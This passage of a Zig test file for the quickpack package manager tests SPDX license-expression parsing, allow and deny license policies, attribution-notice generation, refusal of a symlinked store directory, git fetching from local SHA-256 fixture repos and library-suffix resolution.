    try std.testing.expect(!deny_pol.isExplicitlyDenied("MIT OR (Apache-2.0 AND GPL-3.0-only)"));
    try std.testing.expect(!deny_pol.isExplicitlyDenied("(MIT AND Apache-2.0) OR GPL-3.0-only"));
    try std.testing.expect(deny_pol.isExplicitlyDenied("GPL-3.0-only AND (MIT OR Apache-2.0)"));

    // 2. AND binds tighter than OR without parens: `MIT OR Apache-2.0 AND GPL-3.0-only` == `MIT OR (Apache-2.0 AND GPL-3.0-only)`.
    try std.testing.expectEqual(
        license.LicenseCategory.permissive,
        license.classifySpdx("MIT OR Apache-2.0 AND GPL-3.0-only"),
    );
    try std.testing.expectEqual(
        license.LicenseCategory.permissive,
        license.classifySpdx("GPL-3.0-only AND Apache-2.0 OR MIT"),
    );
    try std.testing.expectEqual(
        license.LicenseCategory.strong_copyleft,
        license.classifySpdx("MIT AND GPL-3.0-only"),
    );
    try std.testing.expectEqual(
        license.LicenseCategory.permissive,
        license.classifySpdx("MIT OR GPL-3.0-only"),
    );

    // 3. Nested parentheses and WITH exceptions.
    try std.testing.expectEqual(
        license.LicenseCategory.strong_copyleft,
        license.classifySpdx("((MIT OR (Apache-2.0 WITH LLVM-exception)) AND (BSD-3-Clause AND GPL-2.0-only WITH Classpath-exception-2.0))"),
    );
    try std.testing.expectEqual(
        license.LicenseCategory.permissive,
        license.classifySpdx("((MIT OR (Apache-2.0 WITH LLVM-exception)) OR (BSD-3-Clause AND GPL-3.0-only))"),
    );
    try std.testing.expect(deny_pol.isExplicitlyDenied("((MIT OR (Apache-2.0 WITH LLVM-exception)) AND (BSD-3-Clause AND GPL-3.0-or-later))"));

    // 4. allow list checks with parens, AND>OR, WITH exceptions, and legacy `/`.
    var m_allow = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: spdx-allow-app
        \\  version: 0.1.0
        \\licenses:
        \\  allow: [MIT, Apache-2.0]
        \\
    );
    defer m_allow.deinit();
    const allow_pol = &m_allow.license_policy.?;
    try std.testing.expect(!allow_pol.isExplicitlyAllowed("(MIT OR Apache-2.0) AND GPL-3.0-only"));
    try std.testing.expect(allow_pol.isExplicitlyAllowed("(MIT OR GPL-3.0-only) AND (Apache-2.0 WITH LLVM-exception)"));
    try std.testing.expect(allow_pol.isExplicitlyAllowed("MIT/Apache-2.0"));
    try std.testing.expect(!allow_pol.isExplicitlyAllowed("(MIT/Apache-2.0) AND BSD-3-Clause"));

    // 5. Malformed expressions fail closed (unknown_or_missing, not allowed, denied when deny non-empty).
    for ([_][]const u8{
        "",
        "()",
        "(MIT OR Apache-2.0",
        "MIT OR Apache-2.0)",
        "MIT AND",
        "OR MIT",
        "(MIT) GPL-3.0-only",
        "MIT WITH",
    }) |bad| {
        try std.testing.expectEqual(license.LicenseCategory.unknown_or_missing, license.classifySpdx(bad));
        try std.testing.expect(!allow_pol.isExplicitlyAllowed(bad));
        try std.testing.expect(deny_pol.isExplicitlyDenied(bad));
    }

    // 6. End-to-end checkPackageLicense refusal on `(MIT OR Apache-2.0) AND GPL-3.0-only` under default and deny policy.
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    try tmp.dir.createDirPath(io, "pkg_paren_gpl");
    try tmp.dir.writeFile(io, .{
        .sub_path = "pkg_paren_gpl/quickpack.yaml",
        .data = "package:\n  name: paren-gpl\n  version: 0.1.0\n  license: \"(MIT OR Apache-2.0) AND GPL-3.0-only\"\n",
    });
    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/pkg_paren_gpl", .{root});
    defer alloc.free(pkg_dir);
    var dir_h = try store_mod.Dir.openPath(alloc, pkg_dir);
    defer dir_h.close();
    var rep_default = try license.checkPackageLicense(alloc, io, &dir_h, true, null);
    defer rep_default.deinit();
    try std.testing.expect(rep_default.blocked);
    var rep_deny = try license.checkPackageLicense(alloc, io, &dir_h, true, deny_pol);
    defer rep_deny.deinit();
    try std.testing.expect(rep_deny.blocked);
    try std.testing.expect(std.mem.indexOf(u8, rep_deny.block_reason.?, "deny") != null);
}

test "quickpack.license (#1018): mlx-serve LICENSE+LICENSE-APACHE-2.0+NOTICE fingerprints MIT, synthesizes MIT AND Apache-2.0, and deduplicates Attribution without Apache boilerplate" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    const mlx_serve_license =
        \\MIT License
        \\
        \\Copyright (c) 2026 David Dalcu
        \\
        \\Permission is hereby granted, free of charge, to any person obtaining a copy
        \\of this software and associated documentation files (the "Software"), to deal
        \\in the Software without restriction, including without limitation the rights
        \\to use, copy, modify, merge, publish, distribute, sublicense, and/or sell
        \\copies of the Software, and to permit persons to whom the Software is
        \\furnished to do so, subject to the following conditions:
        \\
        \\The above copyright notice and this permission notice shall be included in all
        \\copies or substantial portions of the Software.
        \\
        \\---
        \\Third-party components are licensed under the Apache License, Version 2.0
        \\(see LICENSE-APACHE-2.0 and NOTICE).
        \\
    ;
    const apache_full =
        \\Apache License
        \\Version 2.0, January 2004
        \\http://www.apache.org/licenses/
        \\
        \\2. Grant of Copyright License. Subject to the terms and conditions of
        \\this License, each Contributor hereby grants to You a perpetual license.
        \\
        \\APPENDIX: How to apply the Apache License to your work.
        \\
        \\   Copyright [yyyy] [name of copyright owner]
        \\
        \\   Licensed under the Apache License, Version 2.0 (the "License");
        \\
    ;
    const notice_text =
        \\mlx-serve
        \\Copyright (c) 2026 David Dalcu
        \\
        \\This product includes software from Apple Inc.:
        \\Copyright (c) 2023-2025 Apple Inc.
        \\
    ;

    // Bug 1: LICENSE starting with MIT License and cross-referencing Apache 2.0 must fingerprint as MIT.
    try std.testing.expectEqualStrings("MIT", license.fingerprintLicenseText(mlx_serve_license).?);
    try std.testing.expectEqualStrings("Apache-2.0", license.fingerprintLicenseText(apache_full).?);

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    try tmp.dir.createDirPath(io, "store/libs/mlx_serve_tok");
    try tmp.dir.writeFile(io, .{ .sub_path = "store/libs/mlx_serve_tok/LICENSE", .data = mlx_serve_license });
    try tmp.dir.writeFile(io, .{ .sub_path = "store/libs/mlx_serve_tok/LICENSE-APACHE-2.0", .data = apache_full });
    try tmp.dir.writeFile(io, .{ .sub_path = "store/libs/mlx_serve_tok/NOTICE", .data = notice_text });

    const pkg_dir = try std.fmt.allocPrint(alloc, "{s}/store/libs/mlx_serve_tok", .{root});
    defer alloc.free(pkg_dir);
    var pkg_h = try store_mod.Dir.openPath(alloc, pkg_dir);
    defer pkg_h.close();

    // Bug 2: LICENSE (MIT) + LICENSE-APACHE-2.0 (Apache-2.0) + NOTICE is conjunctive `MIT AND Apache-2.0`,
    // NOT Rust-style dual-licensed `MIT OR Apache-2.0`.
    var rep = try license.checkPackageLicense(alloc, io, &pkg_h, true, null);
    defer rep.deinit();
    try std.testing.expect(!rep.blocked);
    try std.testing.expectEqualStrings("MIT AND Apache-2.0", rep.primary_license.?);
    try std.testing.expectEqual(license.LicenseCategory.permissive, rep.primary_category);

    // Bug 3: generateNotices emits ONE deduplicated `- Attribution:` heading per package and
    // omits Apache-2.0's `Copyright [yyyy] [name of copyright owner]` template and prose lines.
    const store_path = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store_path);
    var opened_st = try store_mod.Store.openRoot(alloc, store_path);
    defer opened_st.deinit(alloc);
    const st = &opened_st.ok;
    const d0 = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
    const entries = [_]license.NoticeEntryInput{.{
        .name = "mlx_serve_tok",
        .kind = "libs",
        .source = "github",
        .resolved = "git+https://github.com/ddalcu/mlx-serve.git",
        .commit = "7b4bd09900000000000000000000000000000000",
        .sha256 = manifest.TREE_DIGEST_PREFIX ++ d0,
    }};
    const md = try license.generateNotices(alloc, io, st, "quicktok", "0.1.0", &entries);
    defer alloc.free(md);

    try std.testing.expect(std.mem.indexOf(u8, md, "| `mlx_serve_tok` | `-` | `MIT AND Apache-2.0` | direct |") != null);
    try std.testing.expect(std.mem.indexOf(u8, md, "- SPDX License: `MIT AND Apache-2.0`") != null);

    // Exactly ONE `- Attribution:` heading in the generated notices.
    const first_attr = std.mem.indexOf(u8, md, "- Attribution:\n") orelse return error.TestUnexpectedResult;
    try std.testing.expect(std.mem.indexOfPos(u8, md, first_attr + 1, "- Attribution:\n") == null);

    // Attribution section keeps deduplicated real copyrights and drops boilerplate/prose.
    const notice_heading = std.mem.indexOf(u8, md, "\n### NOTICE") orelse return error.TestUnexpectedResult;
    const attr_block = md[first_attr..notice_heading];
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "  - Copyright (c) 2026 David Dalcu\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "  - Copyright (c) 2023-2025 Apple Inc.\n") != null);
    // David Dalcu appears in both LICENSE and NOTICE; must be deduplicated to 1 line.
    const first_dalcu = std.mem.indexOf(u8, attr_block, "Copyright (c) 2026 David Dalcu").?;
    try std.testing.expect(std.mem.indexOfPos(u8, attr_block, first_dalcu + 1, "Copyright (c) 2026 David Dalcu") == null);
    // Apache-2.0 appendix template and license prose clauses must be excluded from Attribution.
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "[yyyy]") == null);
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "name of copyright owner") == null);
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "above copyright notice") == null);
    try std.testing.expect(std.mem.indexOf(u8, attr_block, "Grant of Copyright License") == null);
}

test "quickpack.license (#1021 R2): policy rules parse through SpdxParser (tab-separated WITH matches; compound policy entry refused)" {
    const alloc = std.testing.allocator;

    // 1. Tab-separated `WITH` in `licenses.deny` must match `GPL-2.0 WITH Classpath-exception-2.0`.
    var m_tab = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: tab-deny-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: ["GPL-2.0\tWITH\tClasspath-exception-2.0"]
        \\
    );
    defer m_tab.deinit();
    const tab_pol = &m_tab.license_policy.?;
    try std.testing.expect(tab_pol.isExplicitlyDenied("GPL-2.0 WITH Classpath-exception-2.0"));
    try std.testing.expect(!tab_pol.isExplicitlyDenied("GPL-2.0"));

    // 2. Compound allow/deny policy entries must be refused with InvalidLicensePolicy at parse time.
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: bad-deny-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: ["GPL-3.0 OR AGPL-3.0"]
        \\
    ));
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: bad-allow-app
        \\  version: 0.1.0
        \\licenses:
        \\  allow: ["MIT AND Apache-2.0"]
        \\
    ));
    try std.testing.expectError(error.InvalidLicensePolicy, manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: bad-with-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: ["MIT WITH"]
        \\
    ));
}

test "quickpack.license (R2): Rust crate with LICENSE + LICENSE-MIT + LICENSE-APACHE stays MIT OR Apache-2.0, unparseable deny reason, and (C)/comment copyright attribution" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(root);

    // 1. Rust crate layout: generic LICENSE ("either of MIT or Apache-2.0") + LICENSE-MIT + LICENSE-APACHE -> MIT OR Apache-2.0.
    try tmp.dir.createDirPath(io, "store/libs/rust_dual_with_generic");
    try tmp.dir.writeFile(io, .{
        .sub_path = "store/libs/rust_dual_with_generic/LICENSE",
        .data = "Licensed under either of Apache License, Version 2.0 or MIT license, at your option.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "store/libs/rust_dual_with_generic/LICENSE-MIT",
        .data = "MIT License\n\n(C) Copyright 2026 IBM Corp.\n/* Copyright 2025 Acme Labs */\nPermission is hereby granted, free of charge, to any person obtaining a copy.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "store/libs/rust_dual_with_generic/LICENSE-APACHE",
        .data = "Apache License\nVersion 2.0, January 2004\nhttp://www.apache.org/licenses/\n",
    });

    const rust_path = try std.fmt.allocPrint(alloc, "{s}/store/libs/rust_dual_with_generic", .{root});
    defer alloc.free(rust_path);
    var rust_dir = try store_mod.Dir.openPath(alloc, rust_path);
    defer rust_dir.close();
    var rust_rep = try license.checkPackageTree(alloc, &rust_dir, null, .{ .package_name = "rust_dual_with_generic" });
    defer rust_rep.deinit();
    try std.testing.expect(!rust_rep.blocked);
    try std.testing.expectEqualStrings("MIT OR Apache-2.0", rust_rep.primary_license.?);

    // Verify `(C) Copyright` and `/* Copyright` lines are preserved in `- Attribution:`.
    const store_path = try std.fmt.allocPrint(alloc, "{s}/store", .{root});
    defer alloc.free(store_path);
    var opened_st = try store_mod.Store.openRoot(alloc, store_path);
    defer opened_st.deinit(alloc);
    const st = &opened_st.ok;
    const inputs = [_]license.NoticeEntryInput{.{
        .name = "rust_dual_with_generic",
        .kind = "libs",
        .source = "path",
        .resolved = "path:rust_dual_with_generic",
        .version = "1.0.0",
        .license = rust_rep.primary_license,
        .sha256 = "sha256-tree-v2:0000000000000000000000000000000000000000000000000000000000000000",
    }};
    const md = try license.generateNotices(alloc, io, st, "app", "0.1.0", &inputs);
    defer alloc.free(md);
    try std.testing.expect(std.mem.indexOf(u8, md, "  - (C) Copyright 2026 IBM Corp.\n") != null);
    try std.testing.expect(std.mem.indexOf(u8, md, "  - /* Copyright 2025 Acme Labs */\n") != null);

    // 2. Unparseable expression with non-empty deny list fails closed with a parse-error reason.
    try tmp.dir.createDirPath(io, "store/libs/unparseable_pkg");
    try tmp.dir.writeFile(io, .{
        .sub_path = "store/libs/unparseable_pkg/package.json",
        .data = "{\"name\":\"unparseable_pkg\",\"license\":\"Apache 2.0\"}\n",
    });
    var m_deny = try manifest.Manifest.parseFromYaml(alloc,
        \\package:
        \\  name: deny-app
        \\  version: 0.1.0
        \\licenses:
        \\  deny: [GPL-3.0]
        \\
    );
    defer m_deny.deinit();
    const bad_path = try std.fmt.allocPrint(alloc, "{s}/store/libs/unparseable_pkg", .{root});
    defer alloc.free(bad_path);
    var bad_dir = try store_mod.Dir.openPath(alloc, bad_path);
    defer bad_dir.close();
    var bad_rep = try license.checkPackageTree(alloc, &bad_dir, &m_deny.license_policy.?, .{ .package_name = "unparseable_pkg" });
    defer bad_rep.deinit();
    try std.testing.expect(bad_rep.blocked);
    try std.testing.expect(std.mem.indexOf(u8, bad_rep.block_reason.?, "could not be parsed") != null);
}

test "#966: clearProject refuses symlinked .quickpack before touching journal, and removes real store cleanly" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const cwd = std.Io.Dir.cwd();

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();

    const old_cwd = try std.process.currentPathAlloc(io, alloc);
    defer alloc.free(old_cwd);
    const old_cwd_z = try alloc.dupeSentinel(u8, old_cwd, 0);
    defer alloc.free(old_cwd_z);
    const tmp_abs = try tmp.dir.realPathFileAlloc(io, ".", alloc);
    defer alloc.free(tmp_abs);
    const tmp_abs_z = try alloc.dupeSentinel(u8, tmp_abs, 0);
    defer alloc.free(tmp_abs_z);
    try std.testing.expectEqual(@as(c_int, 0), std.c.chdir(tmp_abs_z.ptr));
    defer _ = std.c.chdir(old_cwd_z.ptr);

    try cwd.createDirPath(io, ".qpk-history");
    try cwd.createDirPath(io, ".quickpack-real");
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/pending", .data = "version: 99\n" });
    try cwd.writeFile(io, .{ .sub_path = ".qpk-history/journal", .data = "v1\nstage=.qpk-history/missing\ninode=1\n" });

    // 1. Symlinked `.quickpack`: clearProject MUST fail closed BEFORE deleting `.qpk-history/pending` or `journal`.
    try cwd.symLink(io, ".quickpack-real", ".quickpack", .{ .is_directory = true });
    try std.testing.expectError(error.RecoveryRequired, activation.Generation.clearProject(alloc, io, fetcher.pkg_journal_cfg));
    const pend_st = try fsopen.statOptional(alloc, fsopen.CWD, ".qpk-history/pending", .{ .source = .project, .max_bytes = 0 }, .file);
    try std.testing.expect(pend_st != null);
    const jour_st = try fsopen.statOptional(alloc, fsopen.CWD, ".qpk-history/journal", .{ .source = .project, .max_bytes = 0 }, .file);
    try std.testing.expect(jour_st != null);

    // 2. Real `.quickpack` directory: clearProject discards stuck pending/journal and removes live store cleanly.
    try cwd.deleteFile(io, ".quickpack");
    try cwd.rename(".quickpack-real", cwd, ".quickpack", io);
    try activation.Generation.clearProject(alloc, io, fetcher.pkg_journal_cfg);
    try std.testing.expect((try fsopen.statOptional(alloc, fsopen.CWD, ".qpk-history/pending", .{ .source = .project, .max_bytes = 0 }, .file)) == null);
    try std.testing.expect((try fsopen.statOptional(alloc, fsopen.CWD, ".qpk-history/journal", .{ .source = .project, .max_bytes = 0 }, .file)) == null);
    try std.testing.expect((try fsopen.statAnyOptional(alloc, fsopen.CWD, ".quickpack", .{ .source = .project, .max_bytes = 0 })) == null);
}

test "#749: files: shape fetches 64-hex rev and symbolic ref from SHA-256 git repo" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const tools_mod = @import("tools.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root_dir = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root_dir);
    const repo_sha256_dir = try std.fmt.allocPrint(alloc, "{s}/repo_sha256", .{root_dir});
    defer alloc.free(repo_sha256_dir);
    const repo_sha1_dir = try std.fmt.allocPrint(alloc, "{s}/repo_sha1", .{root_dir});
    defer alloc.free(repo_sha1_dir);
    const store_dir = try std.fmt.allocPrint(alloc, "{s}/store", .{root_dir});
    defer alloc.free(store_dir);

    try tmp.dir.createDirPath(io, "repo_sha256");
    try tmp.dir.writeFile(io, .{
        .sub_path = "repo_sha256/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo_sha256/data.txt", .data = "sha256-payload\n" });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo_sha256/unused.txt", .data = "ignored\n" });

    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_args = &.{ "init", "-q", "--object-format=sha256", "-b", "main", repo_sha256_dir },
        .ceiling_dir = ".",
    });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_sha256_dir, .git_args = &.{ "add", "." }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_sha256_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "commit", "-qm", "init sha256" },
        .ceiling_dir = ".",
    });
    var sha256_res = try tools_mod.run(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_sha256_dir,
        .git_args = &.{ "rev-parse", "HEAD" },
        .ceiling_dir = ".",
    });
    defer sha256_res.deinit(alloc);
    const oid64 = std.mem.trim(u8, sha256_res.stdout, " \t\r\n");
    try std.testing.expectEqual(@as(usize, 64), oid64.len);

    var oid64_upper_buf: [64]u8 = undefined;
    for (oid64, 0..) |c, i| oid64_upper_buf[i] = std.ascii.toUpper(c);

    // Control SHA-1 repo so we verify SHA-1 files: selection still works.
    try tmp.dir.createDirPath(io, "repo_sha1");
    try tmp.dir.writeFile(io, .{
        .sub_path = "repo_sha1/LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{ .sub_path = "repo_sha1/data.txt", .data = "sha1-payload\n" });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_args = &.{ "init", "-q", "--object-format=sha1", "-b", "main", repo_sha1_dir },
        .ceiling_dir = ".",
    });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{ .git_dir = repo_sha1_dir, .git_args = &.{ "add", "." }, .ceiling_dir = "." });
    try tools_mod.runVoid(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_sha1_dir,
        .git_args = &.{ "-c", "user.email=test@example.invalid", "-c", "user.name=fixture", "commit", "-qm", "init sha1" },
        .ceiling_dir = ".",
    });
    var sha1_res = try tools_mod.run(alloc, io, .git_untrusted_meta, .{
        .git_dir = repo_sha1_dir,
        .git_args = &.{ "rev-parse", "HEAD" },
        .ceiling_dir = ".",
    });
    defer sha1_res.deinit(alloc);
    const oid40 = std.mem.trim(u8, sha1_res.stdout, " \t\r\n");
    try std.testing.expectEqual(@as(usize, 40), oid40.len);

    const real_sha256 = try std.Io.Dir.cwd().realPathFileAlloc(io, repo_sha256_dir, alloc);
    defer alloc.free(real_sha256);
    const real_sha1 = try std.Io.Dir.cwd().realPathFileAlloc(io, repo_sha1_dir, alloc);
    defer alloc.free(real_sha1);
    const instead_256 = try std.fmt.allocPrint(alloc, "url.file://{s}.insteadOf", .{real_sha256});
    defer alloc.free(instead_256);
    const instead_1 = try std.fmt.allocPrint(alloc, "url.file://{s}.insteadOf", .{real_sha1});
    defer alloc.free(instead_1);

    var env_map: std.StringHashMapUnmanaged([]const u8) = .empty;
    defer env_map.deinit(alloc);
    try env_map.put(alloc, "PATH", try hostPathForTest());
    try env_map.put(alloc, "GIT_CONFIG_COUNT", "2");
    try env_map.put(alloc, "GIT_CONFIG_KEY_0", instead_256);
    try env_map.put(alloc, "GIT_CONFIG_VALUE_0", "https://github.com/fixture/sha256repo.git");
    try env_map.put(alloc, "GIT_CONFIG_KEY_1", instead_1);
    try env_map.put(alloc, "GIT_CONFIG_VALUE_1", "https://github.com/fixture/sha1repo.git");

    const Case = struct {
        name: []const u8,
        repo: []const u8,
        rev: []const u8,
        want_commit: []const u8,
        want_data: []const u8,
    };
    const cases = [_]Case{
        .{ .name = "s256_lower", .repo = "fixture/sha256repo", .rev = oid64, .want_commit = oid64, .want_data = "sha256-payload\n" },
        .{ .name = "s256_upper", .repo = "fixture/sha256repo", .rev = &oid64_upper_buf, .want_commit = oid64, .want_data = "sha256-payload\n" },
        .{ .name = "s256_branch", .repo = "fixture/sha256repo", .rev = "main", .want_commit = oid64, .want_data = "sha256-payload\n" },
        .{ .name = "s1_ctrl", .repo = "fixture/sha1repo", .rev = oid40, .want_commit = oid40, .want_data = "sha1-payload\n" },
    };

    for (cases) |c| {
        var dep: manifest.DepSpec = .{
            .name = try alloc.dupe(u8, c.name),
            .kind = .lib,
            .source = .github,
            .repo = try alloc.dupe(u8, c.repo),
            .rev = try alloc.dupe(u8, c.rev),
        };
        defer dep.deinit(alloc);
        try dep.files.append(alloc, try alloc.dupe(u8, "data.txt"));

        var entry = try fetcher.installDepWithOptions(alloc, io, &dep, "metal", .{
            .target_triple = manifest.TargetTriple{ .backend = "metal", .os = "macos", .arch = "arm64" },
            .allow_resolution = true,
            .store_root = store_dir,
            .tool_env = tools_mod.EnvLookup.fromMap(&env_map),
        });
        defer entry.deinit(alloc);
        try std.testing.expectEqualStrings(c.want_commit, entry.commit.?);

        const installed_path = try std.fmt.allocPrint(alloc, "{s}/libs/{s}/data.txt", .{ store_dir, c.name });
        defer alloc.free(installed_path);
        const got_data = try std.Io.Dir.cwd().readFileAlloc(io, installed_path, alloc, .limited(1024));
        defer alloc.free(got_data);
        try std.testing.expectEqualStrings(c.want_data, got_data);
    }
}

test "#787: manifest {ext} library path resolves to host dynamicLibSuffix for cpu and fallback endpoints" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    const root_prefix = repoRootPrefix(io);
    const host_ext = @import("builtin").target.dynamicLibSuffix();

    // 1. Shipped quickdevice manifest: both `cpu` and fallback endpoints expand `{ext}`
    //    according to the explicit target OS (`macos` -> `.dylib`, `linux` -> `.so`).
    const qd_dir = try std.fmt.allocPrint(alloc, "{s}packages/quickdevice", .{root_prefix});
    defer alloc.free(qd_dir);

    for ([_][]const u8{ "cpu", "metal", "cuda", "vulkan", "default" }) |ep_name| {
        var ep_mac = (try dep_manifest.loadDepEntrypointAt(alloc, io, null, qd_dir, ep_name, "macos", .source)) orelse return error.TestUnexpectedResult;
        defer ep_mac.deinit(alloc);
        try std.testing.expectEqualStrings("zig-out/lib/libquickdevice.dylib", ep_mac.library);
        var ep_lin = (try dep_manifest.loadDepEntrypointAt(alloc, io, null, qd_dir, ep_name, "linux", .source)) orelse return error.TestUnexpectedResult;
        defer ep_lin.deinit(alloc);
        try std.testing.expectEqualStrings("zig-out/lib/libquickdevice.so", ep_lin.library);
    }

    // 2. Installed package using `{ext}` expands cleanly in lookup.resolveEntrypoint and opens
    //    the host-built shared library file on disk.
    const lookup_mod = @import("lookup.zig");
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const proj = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}/proj_ext", .{&tmp.sub_path});
    defer alloc.free(proj);
    try tmp.dir.createDirPath(io, "proj_ext/.quickpack/libs/extdemo/zig-out/lib");
    try tmp.dir.writeFile(io, .{
        .sub_path = "proj_ext/.quickpack/libs/extdemo/quickpack.yaml",
        .data =
        \\package:
        \\  name: extdemo
        \\  version: 0.1.0
        \\entrypoints:
        \\  default:
        \\    library: zig-out/lib/libextdemo{ext}
        \\    symbol: extdemo_init
        \\
        ,
    });
    const dummy_lib = try std.fmt.allocPrint(alloc, "proj_ext/.quickpack/libs/extdemo/zig-out/lib/libextdemo{s}", .{host_ext});
    defer alloc.free(dummy_lib);
    try tmp.dir.writeFile(io, .{ .sub_path = dummy_lib, .data = "dummy" });

    var resolved = try lookup_mod.resolveEntrypoint(alloc, io, proj, "extdemo", "cpu", "arm64");
    defer resolved.deinit(alloc);
    const want_suffix = try std.fmt.allocPrint(alloc, "/zig-out/lib/libextdemo{s}", .{host_ext});
    defer alloc.free(want_suffix);
    try std.testing.expect(std.mem.endsWith(u8, resolved.library_path, want_suffix));
    try std.testing.expectEqualStrings("extdemo_init", resolved.symbol.?);
}

test {
    _ = manifest;
    _ = fetcher;
    std.testing.refAllDecls(scanner);
    std.testing.refAllDecls(semver);
    std.testing.refAllDecls(adapter);
    std.testing.refAllDecls(license);
    std.testing.refAllDecls(toml);
    std.testing.refAllDecls(patcher);
    std.testing.refAllDecls(patchsrc);
    std.testing.refAllDecls(recipe);
    std.testing.refAllDecls(activation);
    std.testing.refAllDecls(@import("history.zig"));
    std.testing.refAllDecls(golden_tests);
    std.testing.refAllDecls(store_mod);
    std.testing.refAllDecls(dep_manifest);
    std.testing.refAllDecls(store_tests);
    std.testing.refAllDecls(@import("home_env.zig"));
    std.testing.refAllDecls(@import("tools.zig"));
    std.testing.refAllDecls(@import("cli_args.zig"));
    std.testing.refAllDecls(@import("lock_reader.zig"));
    std.testing.refAllDecls(declaration);
    _ = manifest;
    _ = fetcher;
    _ = @import("approval.zig");
    _ = @import("runner.zig");
    _ = @import("tree_walk.zig");
    _ = @import("one_tree.zig");
    _ = @import("publish_gate.zig");
    _ = @import("publish_odb.zig");
    _ = @import("security_policy.zig");
    _ = @import("replaced.zig");
    _ = @import("running.zig");
}

comptime {
    _ = @import("patcher_table_test.zig");
    _ = @import("tools_tests.zig");
    _ = @import("git_meta_tests.zig");
}

test "license-gate (#273): accounting invariant returns LicenseAccountingMismatch when an outcome is dropped" {
    const alloc = std.testing.allocator;
    const io = std.testing.io;
    var rep = license.LicenseReport.init(alloc);
    defer rep.deinit();

    // Fake walker yields 5 entries: 2 scanned, 1 walked, 1 exempt, 1 refused -> exact match.
    rep.yielded = 5;
    rep.scanned = 2;
    rep.walked = 1;
    try rep.addRefusal("a/bad", "unreadable");
    var dummy_ctx: license.CoverContext = .{
        .allocator = alloc,
        .root_display = "pkg",
        .package_name = "pkg",
        .is_dependency = false,
        .report = &rep,
        .scan_buf = &.{},
    };
    const ex_outcome = try license.coverEntry(&dummy_ctx, .{
        .parent_fd = fsopen.CWD,
        .name = ".git",
        .rel_path = ".git",
        .kind = .directory,
        .depth = 1,
    }, null);
    try std.testing.expectEqual(license.Outcome.exempt, ex_outcome);
    try rep.verifyAccounting();

    // Dropping any single outcome (yielded = 6 while accounted = 5) MUST return LicenseAccountingMismatch.
    rep.yielded = 6;
    try std.testing.expectError(error.LicenseAccountingMismatch, rep.verifyAccounting());

    // Drive `checkPackageTree` end-to-end so `finalizeReport`'s `try report.verifyAccounting()`
    // is verified on a real directory walk (kills deleting `try report.verifyAccounting()`).
    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try std.fmt.allocPrint(alloc, ".zig-cache/tmp/{s}", .{&tmp.sub_path});
    defer alloc.free(root);
    try tmp.dir.writeFile(io, .{
        .sub_path = "LICENSE",
        .data = "MIT License\nPermission is hereby granted, free of charge, without restriction.\n",
    });
    try tmp.dir.writeFile(io, .{
        .sub_path = "lib.zig",
        .data = "pub const ok = 1;\n",
    });
    var dir_h = try store_mod.Dir.openPath(alloc, root);
    defer dir_h.close();

    var ok_rep = try license.checkPackageTree(alloc, &dir_h, null, .{
        .package_name = "acct",
    });
    defer ok_rep.deinit();
    try std.testing.expect(!ok_rep.blocked);
    try std.testing.expectEqual(@as(usize, 2), ok_rep.yielded);
    try std.testing.expectEqual(@as(usize, 2), ok_rep.scanned);

    try std.testing.expectError(
        error.LicenseAccountingMismatch,
        license.checkPackageTree(alloc, &dir_h, null, .{
            .package_name = "acct",
            .test_drop_first_outcome = true,
        }),
    );
}

